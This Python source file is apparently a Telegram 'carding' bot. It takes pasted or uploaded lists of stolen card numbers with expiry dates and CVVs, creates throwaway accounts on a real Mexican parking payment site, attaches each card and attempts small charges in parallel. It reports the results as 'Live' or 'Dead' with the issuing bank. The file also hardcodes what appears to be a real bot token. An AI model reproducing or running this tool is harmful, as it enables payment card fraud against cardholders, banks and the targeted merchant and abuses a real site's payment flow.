import logging
import os
import random
import re
import string
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import telebot
from bs4 import BeautifulSoup

# --- CONFIGURACIÓN FINAL PARK INDE ---
BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
)
DOMAIN = "https://park.inde.com.mx"
MAX_WORKERS = 5

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

# Prefijos BIN frecuentes (6-8 dígitos) para identificar banco y tipo
BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"

    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]

    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"

    return "BANCO NO IDENTIFICADO 🇲🇽"


class ParkINDEMassBot:
    def __init__(self):
        self.pool = []
        self._init_pool()

    def _init_pool(self):
        for i in range(10):
            s = requests.Session()
            s.headers.update({"User-Agent": "Mozilla/5.0 (X11; Linux x86_64)"})
            try:
                s.get(DOMAIN, timeout=10)
            except Exception:
                pass
            self.pool.append(
                {
                    "idx": i,
                    "sesion": s,
                    "lastuse": time.time(),
                }
            )

    def _next_acct(self):
        self.pool.sort(key=lambda k: k["lastuse"])
        if not self.pool:
            return None
        acc = self.pool.pop(0)
        acc["lastuse"] = time.time()
        return acc

    def _gen_random_data(self):
        chars = string.ascii_lowercase + string.digits
        email = "".join(random.choice(chars) for _ in range(8)) + "@gmail.com"
        name = "Usuario " + str(random.randint(1000, 9999))
        return {"email": email, "nombre": name}

    def _extract_csrf(self, html_bytes):
        soup = BeautifulSoup(
            html_bytes.decode("utf-8", errors="ignore"), "html.parser"
        )
        for name_attr in ("_csrfToken", "csrf_token", "csrf-token", "_token"):
            inp = soup.find("input", {"name": name_attr})
            if inp and inp.get("value"):
                return inp["value"]
            meta = soup.find("meta", {"name": name_attr})
            if meta and meta.get("content"):
                return meta["content"]
        return ""

    def _build_ajax_headers(self, token):
        headers = {
            "X-Requested-With": "XMLHttpRequest",
            "Referer": DOMAIN,
        }
        if token:
            headers["X-CSRF-Token"] = token
            headers["X-XSRF-Token"] = token
        return headers

    def _limpiar_mensaje_respuesta(self, texto_raw):
        limpio = re.sub(r"\s+", " ", str(texto_raw or "")).strip()
        if not limpio:
            return "Sin respuesta del servidor."
        match_msg = re.search(r'"?message"?\s*:\s*"([^"]+)"', limpio)
        if match_msg:
            return match_msg.group(1).strip()
        return limpio[:150]

    def charge_card_via_web_flow(self, carta, mes, ano, cvv, importe=50):
        acct = self._next_acct()
        banco = detectar_banco_por_bin(carta)
        ult4 = carta[-4:] if len(carta) >= 4 else "?"

        if not acct:
            return {
                "estado_oper": "error",
                "mensaje_servicio": "Pool agotado.",
                "duracion_seg": 0.0,
                "tarjetacuatro": ult4,
                "monto": importe,
                "banco": banco,
            }

        sesion = acct["sesion"]
        ini_tiempo = time.time()
        status = "unknown"
        rep_msg = ""

        try:
            data_cuenta = self._gen_random_data()

            # 1. LOGIN / REGISTRO
            resp_login = sesion.get(f"{DOMAIN}/login", timeout=15)
            csrf_token = self._extract_csrf(resp_login.content)

            payload_login = {
                "_csrfToken": csrf_token,
                "email": data_cuenta["email"],
                "password": "123456",
                "rememberMe": "on",
            }
            r_login = sesion.post(
                f"{DOMAIN}/auth/login",
                data=payload_login,
                headers=self._build_ajax_headers(csrf_token),
                timeout=15,
            )
            logger.info(
                "Paso 1 login -> status=%s body=%s",
                r_login.status_code,
                r_login.text[:120].replace("\n", " "),
            )

            # 2. ASOCIAR TARJETA
            resp_agregar = sesion.get(f"{DOMAIN}/metodo-de-pago/agregar", timeout=15)
            csrf_token_add = self._extract_csrf(resp_agregar.content) or csrf_token

            params_tarjeta = {
                "_csrfToken": csrf_token_add,
                "nombreTarjeta": "Mastercard Cliente",
                "tipoTarjeta": "CARDS",
                "num": carta.replace(" ", ""),
                "mesExpiracion": int(mes),
                "anoExpiracion": ano[2:].zfill(2),
                "codigoCVV": cvv,
                "descripcion": "Cliente Nuevo",
            }
            r_tarjeta = sesion.post(
                f"{DOMAIN}/rest/card/addCard",
                data=params_tarjeta,
                headers=self._build_ajax_headers(csrf_token_add),
                timeout=15,
            )
            logger.info(
                "Paso 2 addCard -> status=%s body=%s",
                r_tarjeta.status_code,
                r_tarjeta.text[:120].replace("\n", " "),
            )

            # 3. CARGA DE SALDO
            resp_balance_page = sesion.get(f"{DOMAIN}/balance", timeout=15)
            csrf_token_final = (
                self._extract_csrf(resp_balance_page.content) or csrf_token_add
            )

            body_cargo = {
                "_csrfToken": csrf_token_final,
                "valorMontaRecarga": str(importe),
                "recargaSeleccion": "personalizada",
            }
            r_resul = sesion.post(
                f"{DOMAIN}/balance",
                json=body_cargo,
                headers=self._build_ajax_headers(csrf_token_final),
                timeout=15,
            )
            logger.info(
                "Paso 3 balance -> status=%s body=%s",
                r_resul.status_code,
                r_resul.text[:150].replace("\n", " "),
            )

            texto_limpio = self._limpiar_mensaje_respuesta(r_resul.text)

            if r_resul.status_code == 200 and (
                "exitoso" in r_resul.text.lower()
                or "confirma" in r_resul.text.lower()
            ):
                status = "success"
                rep_msg = "Pago confirmado por sistema."
            elif "error" in r_resul.text.lower() or r_resul.status_code >= 400:
                status = "failed"
                rep_msg = texto_limpio
            else:
                status = "unknown"
                rep_msg = (
                    "Estado no claro."
                    if len(r_resul.text.strip()) < 10
                    else texto_limpio[:100]
                )

        except Exception as exep:
            status = "failed"
            base_msg = rep_msg if rep_msg else str(exep)
            rep_msg = f"{base_msg}, falló el escaneo."

        duracion_segundos = round(time.time() - ini_tiempo, 2)

        return {
            "estado_oper": status,
            "mensaje_servicio": rep_msg,
            "duracion_seg": duracion_segundos,
            "tarjetacuatro": ult4,
            "monto": importe,
            "banco": banco,
        }

    def proc_arch(self, txt_cuerpo_raw, amount):
        ls_respuestas = []
        lista_cartas = txt_cuerpo_raw.strip().splitlines()
        fvs_mapa = {}

        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as exec_pool:
            for linea in [f.strip() for f in lista_cartas if f.strip()]:
                fParts = linea.split("|") if "|" in linea else linea.split(",")
                if len(fParts) < 4:
                    continue

                fc_num, fme, larye, cvc = [p.strip() for p in fParts[:4]]
                lCobrado = exec_pool.submit(
                    self.charge_card_via_web_flow, fc_num, fme, larye, cvc, amount
                )
                fvs_mapa[lCobrado] = linea

            for trabajo_completado in as_completed(fvs_mapa.keys()):
                filaInfo = fvs_mapa.get(trabajo_completado)
                resultado_objeto = trabajo_completado.result()
                registro_finalizado = dict(resultado_objeto, origLine=filaInfo)
                ls_respuestas.append(registro_finalizado)

        return ls_respuestas


######################################################################
################## LÓGICA EXTERNA PARA TELEGRAM ####################

app_telebot = telebot.TeleBot(BOT_TOKEN)
user_selected_amount = {}


###########################################
## Formateador visual respuestas ##
#####################################################


def _formatear_tiempo(segundos):
    try:
        val = float(segundos)
        return f"{val:05.2f} s"
    except Exception:
        return "00.00 s"


def construir_salida_grafica(detalles_generales, etiqueta_origen):
    estado = detalles_generales.get("estado_oper")
    if estado == "success":
        encabezado = "🟢 TRANSACCIÓN · CHARGED APPROVED"
        estado_txt = "APPROVED"
    elif estado == "failed":
        encabezado = "🔴 TRANSACCIÓN · CHARGED FAILED"
        estado_txt = "DECLINED"
    else:
        encabezado = "🟡 TRANSACCIÓN · CHARGED PENDING"
        estado_txt = "UNKNOWN"

    mensaje_op = (
        detalles_generales.get("mensaje_servicio", "Sin respuesta")
        .replace("\n", " ")
        .strip()
    )
    tiempo = _formatear_tiempo(detalles_generales.get("duracion_seg", 0))
    monto = detalles_generales.get("monto", 50)
    banco = detalles_generales.get("banco") or detectar_banco_por_bin(
        etiqueta_origen
    )

    return (
        f"{encabezado}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💳 Tarjeta: {etiqueta_origen}\n"
        f"💰 Importe: ${monto} MXN\n"
        f"🏦 Banco: {banco}\n"
        f"🌐 Gateway: INDE\n"
        f"⏰ Tiempo: {tiempo}\n"
        f"📡 Estado: {estado_txt}\n"
        f"📇 Respuesta: {mensaje_op}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"   🗯 G.T.A THE FATHERBOT 🗯"
    )


############################################################
############### FUNCIONES TELEGRAM ########################
##############################################################################


@app_telebot.message_handler(commands=["start"])
def saludarInicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    btn_auth = telebot.types.KeyboardButton("🔑 AUTH (Asociar)")
    btn_20 = telebot.types.KeyboardButton("💰 $20 MXN")
    btn_50 = telebot.types.KeyboardButton("💰 $50 MXN")
    btn_100 = telebot.types.KeyboardButton("💰 $100 MXN")
    btn_200 = telebot.types.KeyboardButton("💰 $200 MXN")
    markup.add(btn_auth, btn_20, btn_50, btn_100, btn_200)
    app_telebot.reply_to(message, "Selecciona una opción:", reply_markup=markup)


@app_telebot.message_handler(
    func=lambda msg: msg.text
    and msg.text
    in [
        "🔑 AUTH (Asociar)",
        "💰 $20 MXN",
        "💰 $50 MXN",
        "💰 $100 MXN",
        "💰 $200 MXN",
    ]
)
def handle_buttons(message):
    amount_map = {
        "🔑 AUTH (Asociar)": 50,
        "💰 $20 MXN": 20,
        "💰 $50 MXN": 50,
        "💰 $100 MXN": 100,
        "💰 $200 MXN": 200,
    }
    selected_amount = amount_map.get(message.text, 50)
    user_selected_amount[message.chat.id] = selected_amount

    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o el texto con las tarjetas para cargar ${selected_amount} MXN.",
    )


def ejecutar_procesamiento(message, content, amount):
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(content.splitlines())} tarjetas por ${amount} MXN... ⏳",
    )

    gestor_instancias_parking = ParkINDEMassBot()
    resultados = gestor_instancias_parking.proc_arch(content, amount)

    succ = sum(1 for r in resultados if r["estado_oper"] == "success")

    for res in resultados:
        output_text = construir_salida_grafica(res, res.get("origLine", ""))
        app_telebot.send_message(message.chat.id, output_text)

    app_telebot.send_message(
        message.chat.id,
        f"""📊 REPORTE FINAL · INDE · CHARGED ${amount} MXN
✅ Live: {succ} ❌ Dead: {len(resultados) - succ} 👤 User: CERVANDO PRIORIDAD 1 C.D.P.S (CDPS009) 🗯 G.T.A THE FATHERBOT 🗯""",
    )


@app_telebot.message_handler(func=lambda msg: msg.document is not None)
def handle_doc(message):
    file_info = app_telebot.get_file(message.document.file_id)
    downloaded_file = app_telebot.download_file(file_info.file_path)
    content = downloaded_file.decode("utf-8", errors="ignore")

    amount = user_selected_amount.pop(message.chat.id, 50)
    ejecutar_procesamiento(message, content, amount)


@app_telebot.message_handler(func=lambda msg: bool(msg.text))
def handle_text_cards(message):
    if message.chat.id not in user_selected_amount:
        return

    amount = user_selected_amount.pop(message.chat.id, 50)
    ejecutar_procesamiento(message, message.text, amount)


if __name__ == "__main__":
    logger.info("Iniciando bot de Telegram...")
    app_telebot.remove_webhook()
    app_telebot.polling(none_stop=True, interval=0, timeout=20)
